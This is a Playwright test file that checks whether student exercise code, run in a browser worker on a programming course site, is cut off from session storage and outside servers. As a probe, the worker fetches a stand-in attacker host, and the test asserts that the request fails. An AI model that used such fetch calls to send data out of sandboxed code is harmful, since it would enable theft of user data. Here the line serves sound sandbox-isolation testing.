import { expect, test } from "@playwright/test";

const TOPIC = "/materias/introducao-a-programacao/algoritmos/";

test("exercise code cannot reach the student's session or other servers", async ({
  page,
}) => {
  test.slow();
  let requestsOutside = 0;
  await page.route("https://*.supabase.co/**", async (route) => {
    requestsOutside += 1;
    await route.fulfill({ body: "" });
  });
  await page.goto(TOPIC);
  await page.getByRole("button", { name: "Resolver no navegador" }).first().click();
  const editor = page.getByRole("textbox", { name: /Código de/ });
  const workerStarted = page.waitForEvent("worker");
  await editor.fill("import js");
  await page.getByRole("button", { name: "Executar" }).click();
  await expect(page.getByText(/módulo js não está disponível/).first()).toBeVisible({
    timeout: 60_000,
  });

  const worker = await workerStarted;
  const reachable = await worker.evaluate(() =>
    ["BroadcastChannel", "indexedDB", "caches"].filter((name) => name in self),
  );
  const sent = await worker.evaluate(() =>
    fetch("https://attacker.supabase.co/").then(
      () => true,
      () => false,
    ),
  );

  expect(reachable).toEqual([]);
  expect(sent).toBe(false);
  expect(requestsOutside).toBe(0);
});
